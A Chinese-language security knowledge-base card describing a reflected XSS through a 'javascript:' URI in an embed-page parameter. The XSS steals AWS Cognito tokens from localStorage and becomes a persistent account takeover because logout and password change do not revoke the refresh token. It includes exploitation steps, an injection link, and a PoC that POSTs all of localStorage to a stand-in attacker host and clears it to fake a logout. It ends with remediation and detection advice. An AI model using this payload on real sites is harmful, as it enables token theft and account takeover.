---
id: web-generic-xss-javascript-uri-iframe-localstorage-cognito-persistent-ato
title: '嵌入页允许 javascript: 伪协议造成反射型 XSS：读取 localStorage 中的 Cognito 三件套令牌外带，注销/关窗/改密不吊销 refresh token 形成持久型 ATO'
type: scenario
domain: web
path: web/generic/xss
technique: javascript-uri-embed-xss-localstorage-cognito-refresh-token-persistent-ato
tags:
- xss
- reflected-xss
- javascript-uri
- iframe
- localstorage
- cognito
- refresh-token
- ato
- session-revocation
- token-theft
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1275
  verified_at: '2026-12-14T22:24:48+08:00'
  notes: '已对照原文及 5 张图核对：嵌入页 url;url= 参数接受 javascript: 伪协议（图 05 嵌入页弹窗）、localStorage 中 Cognito accessToken/idToken 及用户信息可被 JSON.stringify({...localStorage}) 外带并 clear、注销仅清本地/关窗不撤销授权/改密不使其他设备会话失效、refresh token 可续签均与原文一致；原文未标注受影响版本，未设 affected_versions；无来源字段，路径合法。未验证点：原文未展示 refresh token 实际重放接管接口，域名打码，confidence medium 合理。'
url: /docs/web/generic/xss/web-generic-xss-javascript-uri-iframe-localstorage-cognito-persistent-ato/
draft: false
kb_aliases:
- 'javascript: 伪协议嵌入页 XSS'
- 嵌入页 XSS
- localStorage 令牌窃取
- Cognito token 窃取
- refresh token 持久化
- 注销改密不吊销 token
- 持久型 ATO
---

## 一句话结论

当邀请/反馈类页面把 URL 参数当作嵌入页地址（如 `.../url;url=<地址>`）且不限制协议时，传入 `javascript:alert(document.domain)` 即可在目标源上下文中执行脚本——前端框架默认转义并不能阻止 `javascript:` 伪协议进入 iframe `src`；应用又用 AWS Cognito 并把 `accessToken/idToken/refreshToken` 存在 localStorage，XSS 可以把整个 localStorage 序列化外带后清空（伪装成用户已注销）；由于注销按钮、关闭窗口、修改密码都不会吊销 refresh token，攻击者可在旧 token 过期后继续续签，形成持久型账户接管（ATO）。

## 原理

- **javascript: URI 进入嵌入上下文**：目标把 `url;url=` 这类参数的值作为 iframe/嵌入页地址使用，未做 `http/https` 协议白名单。浏览器对 `iframe src="javascript:..."` 会在该 iframe 所属源（即目标站）执行脚本，于是 `javascript:alert(document.domain)` 弹出目标域，证明是目标源上的反射型 XSS；Angular 等框架的插值转义只处理 HTML 字符串，无法阻止一个被当作 URI 的 `javascript:` scheme。
- **localStorage 中的 Cognito 令牌**：应用未使用 Cookie 会话，而是把 Cognito SDK 的令牌按 `CognitoIdentityServiceProvider.<clientId>.<user>.accessToken / idToken / refreshToken` 等键存进 localStorage，另存 `LastAuthUser`、`username`、`clockDrift` 等。同源 JS 对 localStorage 完全可读，XSS 用 `JSON.stringify({...localStorage})` 即可一次性取走全部令牌与用户信息。
- **外带并伪装注销**：payload 创建 XHR 向攻击者地址 POST 整个 localStorage JSON，随后 `localStorage.clear()`。受害者看到的是“已注销”的状态（本地会话被清空），攻击者却已拿到全部令牌。
- **持久化的设计缺陷**：会话鉴权依赖 `Authorization` 头而不是 Cookie；点击注销只清本地状态，直接关闭窗口时授权 token 不会被撤销；多设备登录后修改密码，其他设备上的会话 token 也不会失效。refresh token 可换发新的 access/id token，因此即使旧 access token 到期，攻击者仍可续期；受害者改密也不影响攻击者已持有的 refresh token，ATO 持续存在。
- **为什么危害升级**：单次反射型 XSS 通常被评为低/中危；一旦与“长期令牌存 localStorage + 注销/改密不吊销”组合，就从一次性会话劫持升级为持久型账户接管，攻击者可在受害者不知情时长期访问账户。
- **边界**：需要嵌入参数接受 `javascript:`（或存在等价的 DOM XSS）；目标把令牌放在 localStorage 而非 httpOnly Cookie；令牌服务端未实现吊销/轮换；若 CSP 限制脚本或 connect-src，需要换用图片信标/DNS 外带。

## 触发条件

- 页面存在把请求参数作为 iframe/嵌入页地址的功能，且允许 `javascript:` 等非 http(s) 协议。
- XSS 在目标源执行（不是被嵌入的第三方源）；受害者（被邀请的客户/租户用户）可被诱导打开攻击链接。
- 认证令牌（含 refresh token）存放在 localStorage/sessionStorage，XSS 可读。
- 服务端在注销、关闭窗口、修改密码时不吊销 token；refresh token 可续签。
- 攻击者有可控的外带接收端，CSP 未阻断。

## 利用步骤

1. 情报收集：确认邀请/反馈链接的参数格式（示例 `.../redacted_url/url;url=http%3A%2F%2F...`）与嵌入方式。
2. 协议注入验证：把参数值替换为 `javascript:alert(document.domain)`，打开链接，若在目标域弹出对话框即确认反射型 XSS；也可用 `javascript:location='https://attacker/phish'` 弹钓鱼页。
3. 枚举存储：在目标页控制台查看 localStorage，确认 Cognito 键（`CognitoIdentityServiceProvider.*.accessToken/idToken/refreshToken`）。
4. 构造窃取 payload：XHR POST `JSON.stringify({...localStorage})` 到攻击者地址，再 `localStorage.clear()` 伪装注销；把 payload 编码进 `javascript:` URI。
5. 诱导受害者打开链接；在攻击者服务器收到包含 access/id/refresh token 与用户信息的 JSON。
6. 验证接管：用 `Authorization: Bearer <accessToken>` 调用 API；access token 过期后用 refresh token 换新；受害者注销/改密后再次尝试，确认令牌仍然有效。
7. 修复验证：禁止 `javascript:` 协议、改用 httpOnly Cookie 或服务端吊销 refresh token 后，链应失效。

## PoC

注入链接：

```text
https://target/redacted_url/url;url=javascript:alert(document.domain)
```

窃取 localStorage 并伪装注销（原文在控制台验证）：

```javascript
var xmlhttp = new XMLHttpRequest();
var theUrl = "https://attacker.example/collect";
xmlhttp.open("POST", theUrl);
xmlhttp.setRequestHeader("Content-Type", "application/json;charset=UTF-8");
xmlhttp.send(JSON.stringify({...localStorage}));
localStorage.clear();
```

收到的数据形如：

```json
{"CognitoIdentityServiceProvider.<clientId>.<user>.accessToken":"...",
 "CognitoIdentityServiceProvider.<clientId>.<user>.idToken":"...",
 "CognitoIdentityServiceProvider.<clientId>.<user>.refreshToken":"...",
 "CognitoIdentityServiceProvider.<clientId>.LastAuthUser":"...",
 "username":"..."}
```

后续用 access token 调 API、用 refresh token 续签，即可在受害者注销/改密后继续接管。

## 变体与关联

- **凭证存储位置变体**：sessionStorage/IndexedDB/`window.__TOKEN__` 等，替换读取语句；可先 `JSON.stringify(localStorage)` 全量带出再离线筛选。
- **XSS 入口变体**：[[web-generic-oauth-login-callbackurl-script-context-xss]]（登录回调参数 `javascript://%0a` 伪协议反射型 XSS）、[[web-generic-xss-img-attr-injection-localstorage-token-exfil]]（img 属性注入存储型 XSS 窃取 localStorage Bearer Token，与本卡在令牌窃取环节同源但入口与持久化分析不同）。
- **持久化变体**：refresh token 轮换缺失、注销只清客户端、改密不吊销其他会话、关闭窗口不撤销授权；JWT 无黑名单时旧 token 在 exp 前一直有效。
- **边界**：CSP 严格限制 script-src/connect-src、令牌改存 httpOnly Cookie、服务端实现吊销与短时效轮换时，ATO 持久性被削弱或消失。

## 检测与防御

- **修复**：嵌入/跳转参数做协议白名单（只允许 http/https），拒绝 `javascript:`、`data:`、`vbscript:`；输出到 iframe src 前用 URL 解析器校验 scheme；前端框架的 sanitizer 不能替代服务端校验。
- **会话安全**：不要把长期 refresh token 放 localStorage；改用 httpOnly+Secure+SameSite Cookie 或内存存储；access token 短时效 + refresh token 轮换；注销、改密、关闭会话时服务端吊销 refresh token 与全部会话。
- **检测**：监控页面中出现 `javascript:` 的 iframe/跳转请求、localStorage 被整体读取后向外域 POST 的行为；服务端检测同一 refresh token 从多地点/多设备使用、注销后仍使用旧 token 的异常；CSP 限制外域 connect/img 请求。
